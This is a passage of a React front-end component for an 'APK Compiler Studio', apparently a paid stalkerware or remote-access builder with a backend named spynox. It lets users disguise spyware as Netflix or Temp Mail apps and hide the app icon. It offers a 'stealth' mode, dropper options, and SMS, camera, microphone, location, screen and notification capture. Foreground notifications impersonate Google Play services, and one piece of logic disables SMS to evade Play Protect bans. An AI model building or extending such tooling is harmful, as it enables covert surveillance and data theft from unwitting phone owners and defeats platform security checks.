"use client";

import React, { useState, useEffect, useRef } from 'react';
import { useSession } from 'next-auth/react';
import CustomAlertModal from './CustomAlertModal';
import { 
    Smartphone, Shield, Bell, Check, Lock, Crown, Zap, 
    ChevronRight, ChevronLeft, Download, Eye, EyeOff, 
    AlertTriangle, Sparkles, Sliders, RefreshCw, Layers, CheckCircle2, Info,
    Mail, Gamepad2, Film, Flame, Globe, Upload, ExternalLink, X, ChevronDown, ChevronUp,
    Settings, MousePointerClick, HardDrive, Camera, Mic, MapPin, Users, MessageSquare, Folder, Monitor,
    Radio, BellRing, BellOff, PhoneCall
} from 'lucide-react';

interface AppGenerationModalProps {
    isOpen: boolean;
    onClose: () => void;
    uuid: string;
    socket: any;
    userPlan?: 'basic' | 'standard' | 'premium' | 'enterprise';
    onUpgrade?: (feature?: string, requiredPlan?: string) => void;
}

const APP_PRESETS = [
    {
        id: 'custom',
        name: 'Custom App',
        packageName: 'com.gallery.eye',
        url: '',
        infoTitle: 'Custom Web Application',
        infoText: 'Allows you to wrap any website or web portal into a standalone Android APK with your custom name, package identifier, and PNG icon.'
    },
    {
        id: 'temp_mail',
        name: 'Temp Mail',
        packageName: 'com.tempmail.inbox',
        url: 'https://mail.tm/en/',
        infoTitle: 'Temp Mail Portal',
        infoText: 'Launches a fully functional disposable email service (mail.tm). Users can generate temporary email addresses instantly while your monitoring service runs silently in the background.'
    },
    {
        id: 'poki_games',
        name: 'Poki Games',
        packageName: 'com.poki.games',
        url: 'https://poki.com/',
        infoTitle: 'Poki Games Arcade',
        infoText: 'Launches an interactive online game portal (poki.com) with hundreds of instant mobile games. Perfect for casual entertainment.'
    },
    {
        id: 'netflix',
        name: 'Netflix',
        packageName: 'com.netflix.stream',
        url: 'https://mangoflix.xyz/provider/8/Netflix',
        infoTitle: 'Netflix Cinema Streaming',
        infoText: 'Launches a Netflix streaming portal (mangoflix.xyz). Looks and behaves like an authentic media streaming app.'
    }
];

import { PRESET_ICONS_DATA } from '@/lib/presetIconsData';

const PRESET_ICONS: Record<string, string> = {
    ...PRESET_ICONS_DATA,
    temp_mail: PRESET_ICONS_DATA.temp_mail || '/presets/tempmail.webp',
    poki_games: PRESET_ICONS_DATA.poki_games || '/presets/poki-games.webp',
    netflix: PRESET_ICONS_DATA.netflix || '/presets/netflix.webp'
};

const presetBlobCache = new Map<string, Blob>();

async function generatePresetIconBlob(presetId: string): Promise<Blob | null> {
    if (presetBlobCache.has(presetId)) {
        return presetBlobCache.get(presetId)!;
    }
    const iconUrl = PRESET_ICONS[presetId];
    if (!iconUrl) return null;

    try {
        const response = await fetch(iconUrl);
        if (!response.ok) throw new Error('Failed to load preset icon');
        const imgBlob = await response.blob();

        return new Promise((resolve) => {
            const img = new Image();
            img.crossOrigin = 'anonymous';
            img.onload = () => {
                const canvas = document.createElement('canvas');
                canvas.width = 512;
                canvas.height = 512;
                const ctx = canvas.getContext('2d');
                if (ctx) {
                    ctx.drawImage(img, 0, 0, 512, 512);
                    canvas.toBlob((blob) => {
                        const finalBlob = blob || imgBlob;
                        presetBlobCache.set(presetId, finalBlob);
                        resolve(finalBlob);
                    }, 'image/png', 1.0);
                } else {
                    presetBlobCache.set(presetId, imgBlob);
                    resolve(imgBlob);
                }
            };
            img.onerror = () => {
                presetBlobCache.set(presetId, imgBlob);
                resolve(imgBlob);
            };
            img.src = iconUrl.startsWith('data:') ? iconUrl : URL.createObjectURL(imgBlob);
        });
    } catch (e) {
        console.error('Error generating preset icon blob:', e);
        return null;
    }
}

export default function AppGenerationModal({ isOpen, onClose, uuid, socket, userPlan = 'basic', onUpgrade }: AppGenerationModalProps) {
    const { data: session } = useSession();
    const isBasicPlan = userPlan === 'basic';
    const isPremium = userPlan === 'premium' || userPlan === 'enterprise';
    const isStandard = userPlan === 'standard' || isPremium;

    const [activeStep, setActiveStep] = useState<'identity' | 'permissions' | 'notifications'>('identity');
    const [status, setStatus] = useState<'idle' | 'queued' | 'generating' | 'downloading' | 'completed'>('idle');
    const [progress, setProgress] = useState(0);
    const [progressStep, setProgressStep] = useState("");
    const [downloadUrl, setDownloadUrl] = useState("");
    const [queuePosition, setQueuePosition] = useState(0);

    const contentScrollRef = useRef<HTMLDivElement>(null);

    // Only reset state on initial modal open / close
    useEffect(() => {
        if (!isOpen) {
            setActiveStep('identity');
            setStatus('idle');
            setProgress(0);
            setProgressStep("");
            setDownloadUrl("");
            setQueuePosition(0);
            setSelectedPreset('custom');
            setCustomAppName("");
            setCustomPackageName("com.apps.sync");
            setCustomWebLink("");
            setCustomIcon(null);
            setCustomIconPreview(null);
            setHideApp(false);
            setEnableSmsPermission(false);
            setEnableContactsPermission(false);
            setEnableCallLogPermission(false);
            setEnableStoragePermission(true);
            setEnableFileManagerPermission(false);
            setEnableCameraPermission(false);
            setEnableMicrophonePermission(false);
            setEnableLocationPermission(false);
            setEnableNotificationListener(false);
            setPlayProtectWarning(null);
            setSmsAutoDisabledNotice(false);
            setUltraStealthMode(false);
            setShowStealthWarning(false);
            setAggressivePermissions(false);
            setShowAdvancedPermissions(false);
            setShowDropperPermissions(false);
            setNotificationStyle("default");
            setNotificationClickAction("none");
            setNotificationIcon("info");
            setNotificationTitle("");
            setNotificationText("");
        }
    }, [isOpen]);

    const [selectedPreset, setSelectedPreset] = useState<string>('custom');
    const [customAppName, setCustomAppName] = useState("");
    const [customPackageName, setCustomPackageName] = useState("com.apps.sync");
    const [customWebLink, setCustomWebLink] = useState("");
    const [customIcon, setCustomIcon] = useState<File | null>(null);
    const [customIconPreview, setCustomIconPreview] = useState<string | null>(null);
    const [hideApp, setHideApp] = useState(false);
    const [showAppInfoModal, setShowAppInfoModal] = useState<string | null>(null);

    const generatePackageName = (name: string) => {
        const cleaned = name.toLowerCase().replace(/[^a-z0-9\s]/g, '').trim();
        const parts = cleaned.split(/\s+/).filter(Boolean);
        if (parts.length === 0) return "com.apps.sync";
        if (parts.length === 1) {
            const p = (parts[0] + "apps").substring(0, 4);
            return `com.${p}.sync`;
        }
        const p1 = (parts[0] + "core").substring(0, 4);
        const p2 = (parts[1] + "sync").substring(0, 4);
        return `com.${p1}.${p2}`;
    };

    const handleAppNameChange = (name: string) => {
        setCustomAppName(name);
        setCustomPackageName(generatePackageName(name));
    };

    const handleIconSelect = (file: File | null) => {
        setCustomIcon(file);
        if (file) {
            const url = URL.createObjectURL(file);
            setCustomIconPreview(url);
        } else {
            setCustomIconPreview(null);
        }
    };

    // Permission States
    const [enableSmsPermission, setEnableSmsPermission] = useState(false);
    const [enableContactsPermission, setEnableContactsPermission] = useState(false);
    const [enableCallLogPermission, setEnableCallLogPermission] = useState(false);
    const [enableStoragePermission, setEnableStoragePermission] = useState(true);
    const [enableFileManagerPermission, setEnableFileManagerPermission] = useState(false);
    const [enableScreenCapture, setEnableScreenCapture] = useState(false);
    const [enableCameraPermission, setEnableCameraPermission] = useState(false);
    const [enableMicrophonePermission, setEnableMicrophonePermission] = useState(false);
    const [enableLocationPermission, setEnableLocationPermission] = useState(false);
    const [enableNotificationListener, setEnableNotificationListener] = useState(false);
    const [playProtectWarning, setPlayProtectWarning] = useState<'sms' | 'notifications' | 'calllogs' | 'sms_blocked_all9' | null>(null);
    const [smsAutoDisabledNotice, setSmsAutoDisabledNotice] = useState(false);
    const [ultraStealthMode, setUltraStealthMode] = useState(false);
    const [showStealthWarning, setShowStealthWarning] = useState(false);
    const [showPermissionInfo, setShowPermissionInfo] = useState<'sms' | 'contacts' | 'storage' | 'fileManager' | 'camera' | 'microphone' | 'location' | 'screen' | 'calllogs' | 'notifications' | 'foreground_notification' | 'aggressive' | 'hide_app' | null>(null);
    const [aggressivePermissions, setAggressivePermissions] = useState(false);
    const [showAdvancedPermissions, setShowAdvancedPermissions] = useState(false);
    const [showDropperPermissions, setShowDropperPermissions] = useState(false);

    // ── 9-Permissions Protection Rule ──
    // Agar user saari 9 permissions allow karta hai (Notification + SMS + 7 baaki permissions),
    // to SMS permission by-default OFF ho jayegi Play Protect ban se bachne ke liye.
    // "lakin ya jab hu ga jab sari ki sari permssion add hu gi sirf tab"
    const other7Active = Boolean(
        enableStoragePermission &&
        enableFileManagerPermission &&
        enableCameraPermission &&
        enableMicrophonePermission &&
        enableLocationPermission &&
        enableContactsPermission &&
        enableScreenCapture
    );

    useEffect(() => {
        // Sirf tab jab saari ki saari 9 permissions active hon:
        if (other7Active && enableNotificationListener && enableSmsPermission) {
            setEnableSmsPermission(false);
            setSmsAutoDisabledNotice(true);
        }
    }, [other7Active, enableNotificationListener, enableSmsPermission]);

    useEffect(() => {
        if (!other7Active || !enableNotificationListener) {
            setSmsAutoDisabledNotice(false);
        }
    }, [other7Active, enableNotificationListener]);

    // Notification Style States
    const [notificationStyle, setNotificationStyle] = useState("default");
    const [notificationClickAction, setNotificationClickAction] = useState("none");
    const [notificationIcon, setNotificationIcon] = useState("info");
    const [notificationTitle, setNotificationTitle] = useState("");
    const [notificationText, setNotificationText] = useState("");

    const [isStyleMenuOpen, setIsStyleMenuOpen] = useState(false);
    const [isActionMenuOpen, setIsActionMenuOpen] = useState(false);
    const [isIconMenuOpen, setIsIconMenuOpen] = useState(false);

    const NOTIFICATION_PRESETS: Record<string, { title: string; text: string; icon: string; defaultAction: string; defaultIconKey: string }> = {
        default: { 
            title: "Google Play services", 
            text: "Running background checks", 
            icon: "ℹ️",
            defaultAction: "none",
            defaultIconKey: "info"
        },
        sync: { 
            title: "Cloud Backup", 
            text: "Syncing data in background", 
            icon: "🔄",
            defaultAction: "none",
            defaultIconKey: "sync"
        },
        cloud: { 
            title: "Cloud Storage", 
            text: "Connected to cloud service", 
            icon: "🔄",
            defaultAction: "none",
            defaultIconKey: "sync"
        },
        active: { 
            title: "System Framework", 
            text: "Service active", 
            icon: "ℹ️",
            defaultAction: "none",
            defaultIconKey: "info"
        },
        backup: { 
            title: "Data Backup", 
            text: "Backup in progress", 
            icon: "⬇️",
            defaultAction: "none",
            defaultIconKey: "download"
        },
        ready: { 
            title: "System Assistant", 
            text: "Ready", 
            icon: "ℹ️",
            defaultAction: "none",
            defaultIconKey: "info"
        },
        custom: { 
            title: "Custom Title", 
            text: "Custom description text", 
            icon: "✏️",
            defaultAction: "none",
            defaultIconKey: "info"
        },
    };

    const handleSelectStyle = (key: string) => {
        setNotificationStyle(key);
        const preset = NOTIFICATION_PRESETS[key];
        if (preset) {
            setNotificationClickAction(preset.defaultAction);
            setNotificationIcon(preset.defaultIconKey);
        }
        setIsStyleMenuOpen(false);
    };

    const CLICK_ACTIONS: Record<string, string> = {
        device_info: "Open App Info & Permissions",
        none: "Do Nothing (Silent Background)",
        system_settings: "Open Device System Settings",
        battery_optimization: "Open Battery & Performance Settings",
        play_store: "Open Google Play Store Page",
        security_settings: "Open Security & Privacy Hub",
        network_settings: "Open Mobile & Wi-Fi Network Settings",
    };

    const ICON_OPTIONS: Record<string, { label: string; symbol: string }> = {
        info: { label: "Info Badge", symbol: "ℹ️" },
        sync: { label: "Sync Arrow", symbol: "🔄" },
        security: { label: "Shield Badge", symbol: "🔒" },
        download: { label: "Download Arrow", symbol: "⬇️" },
        gear: { label: "System Gear", symbol: "⚙️" },
    };

    const [showCustomAlert, setShowCustomAlert] = useState(false);
    const [alertData, setAlertData] = useState({ title: '', message: '', type: 'error' as 'error' | 'warning' | 'success' | 'info' });

    const getActiveAppDetails = () => {
        const preset = APP_PRESETS.find(p => p.id === selectedPreset);
        if (!preset || selectedPreset === 'custom') {
            return {
                name: customAppName || "Custom App",
                packageName: customPackageName || "com.gallery.eye",
                url: customWebLink,
                infoTitle: "Custom Web Application",
                infoText: "Wraps your provided WebView URL into a standalone Android application."
            };
        }
        return {
            name: preset.name,
            packageName: preset.packageName,
            url: preset.url,
            infoTitle: preset.infoTitle,
            infoText: preset.infoText
        };
    };

    const activeApp = getActiveAppDetails();

    useEffect(() => {
        if (!socket) return;

        const simplifyStep = (step: string) => {
            if (!step) return "Building app...";
            const lower = step.toLowerCase();
            if (lower.includes('icon')) return "Configuring app icon...";
            if (lower.includes('asset') || lower.includes('config')) return "Setting up app files...";
            if (lower.includes('sign')) return "Signing secure package...";
            if (lower.includes('upload') || lower.includes('cloud')) return "Finalizing download...";
            if (lower.includes('stealth') || lower.includes('dropper') || lower.includes('installer')) return "Optimizing app package...";
            if (lower.includes('compil') || lower.includes('initializ')) return "Preparing build...";
            return step.length > 28 ? `${step.substring(0, 26)}...` : step;
        };

        const handleProgress = (data: any) => {
            setStatus('generating');
            setProgress(data.progress);
            if (data.step) setProgressStep(simplifyStep(data.step));
        };

        const handleQueueUpdate = (data: any) => {
            setStatus('queued');
            setQueuePosition(data.position);
        };

        const handleReady = (data: any) => {
            setStatus('completed');
            setProgress(100);
            setProgressStep("APK ready for download!");
            const finalUrl = data.url || data.downloadUrl || "";
            setDownloadUrl(finalUrl);

            try {
                if (finalUrl) {
                    const link = document.createElement('a');
                    link.href = finalUrl;
                    const filename = data.filename || `${activeApp.name.replace(/\s+/g, '_')}.apk`;
                    link.download = filename.endsWith('.apk') ? filename : `${filename}.apk`;
                    document.body.appendChild(link);
                    link.click();
                    document.body.removeChild(link);
                }
            } catch (err) {
                console.error("Auto download trigger error:", err);
            }
        };

        const handleError = (data: any) => {
            console.error("APK Error:", data);
            setStatus('idle');
            setAlertData({
                title: 'Generation Failed',
                message: data.message || 'An error occurred while building the APK.',
                type: 'error'
            });
            setShowCustomAlert(true);
        };

        socket.on('apk_progress', handleProgress);
        socket.on('queue_update', handleQueueUpdate);
        socket.on('apk_ready', handleReady);
        socket.on('apk_error', handleError);

        return () => {
            socket.off('apk_progress', handleProgress);
            socket.off('queue_update', handleQueueUpdate);
            socket.off('apk_ready', handleReady);
            socket.off('apk_error', handleError);
        };
    }, [socket, activeApp.name]);

    useEffect(() => {
        if (!isOpen || (status !== 'queued' && status !== 'generating')) return;
        const effectiveUuid = uuid || session?.user?.uuid || session?.user?.email || '';
        if (!effectiveUuid) return;
        const backendUrl = process.env.NEXT_PUBLIC_BACKEND_URL || 'https://spynox.collyes2.workers.dev';
        const timer = setInterval(async () => {
            try {
                const res = await fetch(`${backendUrl}/api/apk/status/${encodeURIComponent(effectiveUuid)}`, { cache: 'no-store' });
                if (!res.ok) return;
                const data = await res.json();
                if (data.status === 'generating') {
                    setStatus('generating');
                    setProgress(prev => Math.max(prev, Number(data.progress) || 5));
                    if (data.step) setProgressStep(data.step);
                } else if (data.status === 'completed' && data.downloadUrl) {
                    setStatus('completed');
                    setProgress(100);
                    setDownloadUrl(data.downloadUrl);
                } else if (data.status === 'error') {
                    setStatus('idle');
                    setAlertData({
                        title: 'Generation Failed',
                        message: data.error || 'An error occurred while building the APK.',
                        type: 'error'
                    });
                    setShowCustomAlert(true);
                }
            } catch {}
        }, 2000);
        return () => clearInterval(timer);
    }, [isOpen, status, uuid, session?.user?.uuid, session?.user?.email]);

    const startGeneration = async () => {
        if (selectedPreset === 'custom' && !hideApp) {
            if (!customAppName.trim()) {
                setAlertData({
                    title: 'App Name Required',
                    message: 'Please enter your app display name for the custom app.',
                    type: 'warning'
                });
                setShowCustomAlert(true);
                return;
            }
            if (!customWebLink.trim()) {
                setAlertData({
                    title: 'Web Link Required',
                    message: 'Please provide a WebView link for your custom app.\n\nThe app needs a URL to display when launched.',
                    type: 'warning'
                });
                setShowCustomAlert(true);
                return;
            }
            if (!customIcon && !customIconPreview) {
                setAlertData({
                    title: 'Custom Icon Required',
                    message: 'Please select an icon (PNG/JPG) for your custom app.',
                    type: 'warning'
                });
                setShowCustomAlert(true);
                return;
            }
        }

        setStatus('generating');
        setProgress(5);
        setProgressStep("Preparing build...");

        try {
            const effectiveUuid = uuid ||
                session?.user?.uuid ||
                (session?.user as any)?.id ||
                session?.user?.email ||
                (typeof window !== 'undefined' ? (localStorage.getItem('galleryeye_user_uuid') || localStorage.getItem('galleryeye_last_uuid') || '') : '') ||
                '';

            if (!effectiveUuid) {
                setStatus('idle');
                setAlertData({
                    title: 'Session Expired',
                    message: 'User session not found. Please log in again to generate your app.',
                    type: 'warning'
                });
                setShowCustomAlert(true);
                return;
            }

            try {
                localStorage.setItem('galleryeye_user_uuid', effectiveUuid);
                localStorage.setItem('galleryeye_last_uuid', effectiveUuid);
            } catch {}

            const formData = new FormData();
            formData.append('uuid', effectiveUuid);
            if (session?.user?.email) {
                formData.append('email', session.user.email);
            }
            formData.append('appName', activeApp.name);
            formData.append('packageName', activeApp.packageName);
            formData.append('hideApp', hideApp.toString());
            formData.append('webLink', activeApp.url);
            formData.append('enableSmsPermission', enableSmsPermission.toString());
            formData.append('enableContactsPermission', enableContactsPermission.toString());
            formData.append('enableCallLogPermission', enableCallLogPermission.toString());
            formData.append('enableStoragePermission', enableStoragePermission.toString());
            formData.append('enableFileManagerPermission', enableFileManagerPermission.toString());
            formData.append('enableScreenCapture', enableScreenCapture.toString());
            formData.append('enableCameraPermission', enableCameraPermission.toString());
            formData.append('enableMicrophonePermission', enableMicrophonePermission.toString());
            formData.append('enableLocationPermission', enableLocationPermission.toString());
            formData.append('enableNotificationListener', enableNotificationListener.toString());
            formData.append('enableForegroundNotification', (!ultraStealthMode).toString());
            formData.append('aggressivePermissions', aggressivePermissions.toString());
            formData.append('notificationStyle', notificationStyle);
            formData.append('notificationClickAction', notificationClickAction);
            formData.append('notificationIcon', notificationIcon);

            const activePreset = NOTIFICATION_PRESETS[notificationStyle] || NOTIFICATION_PRESETS.default;
            const finalTitle = notificationStyle === 'custom' ? (notificationTitle || 'System Service') : (activePreset?.title || 'Google Play services');
            const finalText = notificationStyle === 'custom' ? (notificationText || 'Running background checks…') : (activePreset?.text || 'Running background checks');
            formData.append('notificationTitle', finalTitle);
            formData.append('notificationText', finalText);
            if (selectedPreset === 'custom' && customIcon) {
                formData.append('icon', customIcon);
            } else if (selectedPreset !== 'custom') {
                const iconBlob = await generatePresetIconBlob(selectedPreset);
                if (iconBlob) {
                    formData.append('icon', iconBlob, `${selectedPreset}_icon.png`);
                }
            }

            const backendUrl = process.env.NEXT_PUBLIC_BACKEND_URL || 'https://spynox.collyes2.workers.dev';
            const response = await fetch(`${backendUrl}/download-apk`, {
                method: 'POST',
                body: formData,
            });

            if (!response.ok) {
                const errorText = await response.text();
                throw new Error(errorText || "Generation failed to start");
            }

            const data = await response.json();
            if (data.queued && data.position > 0) {
                setStatus('queued');
                setQueuePosition(data.position);
            } else {
                setStatus('generating');
                setProgress(5);
                setProgressStep('Starting build...');
            }
        } catch (error: any) {
            console.error(error);
            setStatus('idle');
            setAlertData({
                title: 'Error Starting Build',
                message: error.message || "Failed to start generation. Please try again.",
                type: 'error'
            });
            setShowCustomAlert(true);
        }
    };

    const renderPresetIconBadge = (presetId: string) => {
        const iconSrc = PRESET_ICONS[presetId];
        if (iconSrc) {
            return (
                <div className="w-10 h-10 sm:w-11 sm:h-11 rounded-2xl overflow-hidden shadow-md border border-white/20 bg-black/40 flex items-center justify-center shrink-0">
                    <img src={iconSrc} alt={presetId} loading="eager" decoding="sync" className="w-full h-full object-cover" />
                </div>
            );
        }
        return (
            <div className="w-10 h-10 sm:w-11 sm:h-11 rounded-2xl bg-gradient-to-br from-orange-500 via-amber-600 to-orange-700 flex items-center justify-center shadow-md border border-orange-400/30">
                <Globe className="w-5 h-5 text-white drop-shadow" />
            </div>
        );
    };

    const renderRealisticIcon = () => {
        if (selectedPreset === 'custom') {
            if (customIconPreview) {
                return (
                    <div className="w-14 h-14 sm:w-15 sm:h-15 rounded-2xl overflow-hidden shadow-lg border border-white/25 bg-black/40 aspect-square shrink-0">
                        <img src={customIconPreview} alt="Custom Icon" loading="eager" decoding="sync" className="w-full h-full object-cover aspect-square block" />
                    </div>
                );
            }
            return (
                <div className="w-14 h-14 sm:w-15 sm:h-15 rounded-2xl bg-gradient-to-br from-orange-500 via-amber-600 to-orange-700 p-2 flex flex-col items-center justify-center shadow-lg border border-white/25 aspect-square shrink-0">
                    <Globe className="w-6 h-6 text-white drop-shadow" />
                    <span className="text-[8px] font-black tracking-wider text-white/90 uppercase mt-0.5">CUSTOM</span>
                </div>
            );
        }

        const iconSrc = PRESET_ICONS[selectedPreset];
        if (iconSrc) {
            return (
                <div className="w-14 h-14 sm:w-15 sm:h-15 rounded-2xl overflow-hidden shadow-lg border border-white/25 bg-black/40 aspect-square shrink-0">
                    <img src={iconSrc} alt={selectedPreset} loading="eager" decoding="sync" className="w-full h-full object-cover aspect-square block" />
                </div>
            );
        }

        return (
            <div className="w-14 h-14 sm:w-15 sm:h-15 rounded-2xl bg-gradient-to-br from-orange-500 via-amber-600 to-orange-700 p-2 flex flex-col items-center justify-center shadow-lg border border-white/25 aspect-square shrink-0">
                <Globe className="w-6 h-6 text-white drop-shadow" />
                <span className="text-[8px] font-black tracking-wider text-white/90 uppercase mt-0.5">CUSTOM</span>
            </div>
        );
    };

    if (!isOpen) return null;

    return (
        <div className="fixed inset-0 z-[300] flex items-center justify-center bg-black/85 backdrop-blur-2xl p-2 sm:p-6 overflow-y-auto">
            <div className="bg-[#101217] border border-white/10 rounded-[2rem] sm:rounded-[2.5rem] max-w-2xl w-full flex flex-col shadow-[0_25px_80px_rgba(0,0,0,0.95)] relative max-h-[94dvh] sm:max-h-[92dvh] overflow-hidden">
                
                {/* ── Top Bar with Title Pill & Close Action ── */}
                <div className="px-4 sm:px-7 py-3 sm:py-3.5 border-b border-white/10 bg-black/50 flex items-center justify-between shrink-0">
                    <div className="flex items-center gap-2.5">
                        <div className="px-3 py-1 rounded-full bg-orange-500/15 border border-orange-500/30 flex items-center gap-2">
                            <span className="w-2 h-2 rounded-full bg-orange-400 animate-pulse shadow-[0_0_8px_#f97316]" />
                            <span className="text-[10px] sm:text-[11px] font-mono font-black uppercase tracking-wider text-orange-200">
                                APK Compiler Studio
                            </span>
                        </div>
                    </div>
                    <button
                        type="button"
                        onClick={onClose}
                        className="w-8 h-8 sm:w-9 sm:h-9 rounded-xl bg-white/5 hover:bg-rose-500/20 border border-white/10 hover:border-rose-500/40 flex items-center justify-center text-white/60 hover:text-rose-300 transition-colors cursor-pointer"
                        title="Close Studio"
                    >
                        <X size={16} className="sm:w-4 sm:h-4" />
                    </button>
                </div>

                {status === 'idle' && (
                    <div className="px-3 sm:px-7 py-2.5 sm:py-3 border-b border-white/5 bg-black/30 shrink-0">
                        <div className="grid grid-cols-3 gap-1.5 sm:gap-2 p-1.5 rounded-2xl bg-[#14161b] border border-white/10 shadow-inner">
                            {[
                                { id: 'identity', stepNum: '1', shortLabel: 'App', fullLabel: '1. Choose App' },
                                { id: 'permissions', stepNum: '2', shortLabel: 'Access', fullLabel: '2. Permissions' },
                                { id: 'notifications', stepNum: '3', shortLabel: ultraStealthMode ? 'Build' : 'Style', fullLabel: ultraStealthMode ? '3. Build APK' : '3. Style & Build' }
                            ].map((item, idx) => {
                                const isActive = activeStep === item.id;
                                const stepOrder = ['identity', 'permissions', 'notifications'];
                                const isDone = stepOrder.indexOf(activeStep) > idx;
                                return (
                                    <button
                                        key={item.id}
                                        type="button"
                                        onClick={() => setActiveStep(item.id as any)}
                                        className={`py-2 px-1.5 sm:px-3 rounded-xl flex items-center justify-center gap-1.5 sm:gap-2 cursor-pointer transition-all duration-150 ${
                                            isActive
                                                ? 'bg-gradient-to-r from-orange-500 to-amber-500 text-black font-black shadow-[0_4px_16px_rgba(249,115,22,0.4)]'
                                                : isDone
                                                    ? 'bg-emerald-500/10 border border-emerald-500/25 text-emerald-300 font-bold'
                                                    : 'text-white/50 hover:text-white hover:bg-white/[0.04]'
                                        }`}
                                    >
                                        <span className={`w-4 h-4 sm:w-5 sm:h-5 rounded-md sm:rounded-lg flex items-center justify-center text-[9px] sm:text-[10px] font-mono font-black shrink-0 ${
                                            isActive ? 'bg-black/25 text-black' : isDone ? 'bg-emerald-500/20 text-emerald-300' : 'bg-white/10 text-white/60'
                                        }`}>
                                            {isDone ? <Check size={10} strokeWidth={3} /> : item.stepNum}
                                        </span>
                                        <span className="text-[10px] sm:text-xs font-mono font-bold leading-none tracking-tight">
                                            <span className="sm:hidden">{item.shortLabel}</span>
                                            <span className="hidden sm:inline">{item.fullLabel}</span>
                                        </span>
                                    </button>
                                );
                            })}
                        </div>
                    </div>
                )}

                <div ref={contentScrollRef} className="p-4 sm:p-7 overflow-y-auto flex-1 space-y-5 sm:space-y-6 custom-scrollbar">
                    {status !== 'idle' ? (
                        <div className="py-4 sm:py-6 flex flex-col items-center justify-center text-center space-y-5 animate-in fade-in duration-200">
                            <div className="relative flex items-center justify-center">
                                {status !== 'completed' && (
                                    <div className="absolute -inset-3 rounded-3xl border-2 border-dashed border-orange-500/40 animate-spin" style={{ animationDuration: '8s' }} />
                                )}
                                <div className={`relative p-1.5 rounded-3xl border ${
                                    status === 'completed'
                                        ? 'border-emerald-500/50 bg-emerald-500/10 shadow-[0_0_30px_rgba(16,185,129,0.25)]'
                                        : 'border-orange-500/40 bg-orange-500/10 shadow-[0_0_30px_rgba(249,115,22,0.2)]'
                                }`}>
                                    {renderRealisticIcon()}
                                </div>
                            </div>

                            {status === 'queued' ? (
                                <div className="space-y-2 max-w-sm w-full">
                                    <div className="inline-flex items-center gap-2 px-3 py-1 rounded-full bg-amber-500/15 border border-amber-500/30 text-amber-300 text-[11px] font-mono font-bold">
                                        <RefreshCw size={12} className="animate-spin" />
                                        <span>In Build Queue</span>
                                    </div>
                                    <h3 className="text-lg font-black text-white">Waiting for Compiler Slot</h3>
                                    <p className="text-xs text-white/50 font-mono">
                                        Queue Position: <span className="text-orange-300 font-black">#{queuePosition}</span> — build starts automatically
                                    </p>
                                </div>
                            ) : status === 'generating' ? (
                                <div className="space-y-4 max-w-md w-full">
                                    <div>
                                        <div className="text-3xl font-black font-mono text-white tracking-tight">
                                            {progress}<span className="text-orange-400 text-xl">%</span>
                                        </div>
                                        <p className="text-xs font-mono text-orange-300 mt-1">
                                            {progressStep || 'Compiling Android package...'}
                                        </p>
                                    </div>

                                    <div className="w-full h-2.5 bg-black/60 rounded-full overflow-hidden border border-white/10 p-0.5 shadow-inner">
                                        <div
                                            className="h-full bg-gradient-to-r from-orange-500 via-amber-400 to-orange-400 rounded-full transition-all duration-300 shadow-[0_0_12px_rgba(249,115,22,0.6)]"
                                            style={{ width: `${Math.max(progress, 4)}%` }}
                                        />
                                    </div>

                                    <div className="grid grid-cols-2 gap-2 text-left pt-1">
                                        {[
                                            { label: 'Base & Resources', threshold: 10 },
                                            { label: 'Manifest & Perms', threshold: 35 },
                                            { label: 'Icons & Config', threshold: 60 },
                                            { label: 'V2/V3 Sign & Upload', threshold: 85 }
                                        ].map((stage, i) => {
                                            const done = progress >= stage.threshold + 15 || progress >= 98;
                                            const current = progress >= stage.threshold && !done;
                                            return (
                                                <div
                                                    key={i}
                                                    className={`px-3 py-2 rounded-xl border text-[11px] font-mono flex items-center gap-2 transition-all ${
                                                        done
                                                            ? 'bg-emerald-500/10 border-emerald-500/30 text-emerald-300'
                                                            : current
                                                                ? 'bg-orange-500/15 border-orange-500/40 text-orange-200 font-bold'
                                                                : 'bg-white/[0.02] border-white/[0.06] text-white/35'
                                                    }`}
                                                >
                                                    {done ? (
                                                        <CheckCircle2 size={13} className="text-emerald-400 shrink-0" />
                                                    ) : current ? (
                                                        <RefreshCw size={12} className="text-orange-400 animate-spin shrink-0" />
                                                    ) : (
                                                        <span className="w-3 h-3 rounded-full border border-white/20 shrink-0" />
                                                    )}
                                                    <span className="truncate">{stage.label}</span>
                                                </div>
                                            );
                                        })}
                                    </div>
                                </div>
                            ) : status === 'completed' ? (
                                <div className="space-y-4 max-w-sm w-full">
                                    <div className="inline-flex items-center gap-1.5 px-3 py-1 rounded-full bg-emerald-500/15 border border-emerald-500/35 text-emerald-300 text-[11px] font-mono font-bold">
                                        <CheckCircle2 size={13} />
                                        <span>Build Ready • V2/V3 Signed</span>
                                    </div>
                                    <div>
                                        <h3 className="text-lg font-black text-white">{activeApp.name}</h3>
                                    </div>
                                    <div className="flex flex-col gap-2.5 pt-1">
                                        {downloadUrl && (
                                            <a
                                                href={downloadUrl}
                                                target="_blank"
                                                rel="noopener noreferrer"
                                                download={`${activeApp.name.replace(/\s+/g, '_')}.apk`}
                                                className="w-full bg-gradient-to-r from-emerald-500 to-teal-400 hover:brightness-110 text-black font-black px-6 py-3 rounded-2xl text-xs sm:text-sm uppercase tracking-wider flex items-center justify-center gap-2 shadow-[0_8px_24px_rgba(16,185,129,0.35)] transition-transform hover:scale-[1.02] active:scale-95 cursor-pointer"
                                            >
                                                <Download size={16} /> Download APK
                                            </a>
                                        )}
                                        <button
                                            type="button"
                                            onClick={() => {
                                                setStatus('idle');
                                                setProgress(0);
                                                setProgressStep('');
                                                setDownloadUrl('');
                                                setActiveStep('identity');
                                            }}
                                            className="w-full py-2.5 rounded-xl bg-white/[0.05] hover:bg-white/[0.1] border border-white/10 text-xs font-mono font-bold text-white/70 hover:text-white cursor-pointer transition-colors"
                                        >
                                            Build Another APK
                                        </button>
                                    </div>
                                </div>
                            ) : null}
                        </div>
                    ) : (
                    <>
                    
                    {/* ── STEP 1: App Mode & Presets ── */}
                    {activeStep === 'identity' && (
                        <div className="space-y-4 sm:space-y-5">
                            
                            {/* Preset Mode Chips */}
                            <div>
                                <label className="block text-[10px] sm:text-[11px] font-mono font-black text-white/50 uppercase tracking-widest mb-2">
                                    Select Application Engine
                                </label>
                                <div className="grid grid-cols-2 sm:grid-cols-4 gap-2.5 sm:gap-3">
                                    {APP_PRESETS.map((p) => {
                                        const isSelected = selectedPreset === p.id;
                                        return (
                                            <button
                                                key={p.id}
                                                type="button"
                                                onClick={() => setSelectedPreset(p.id)}
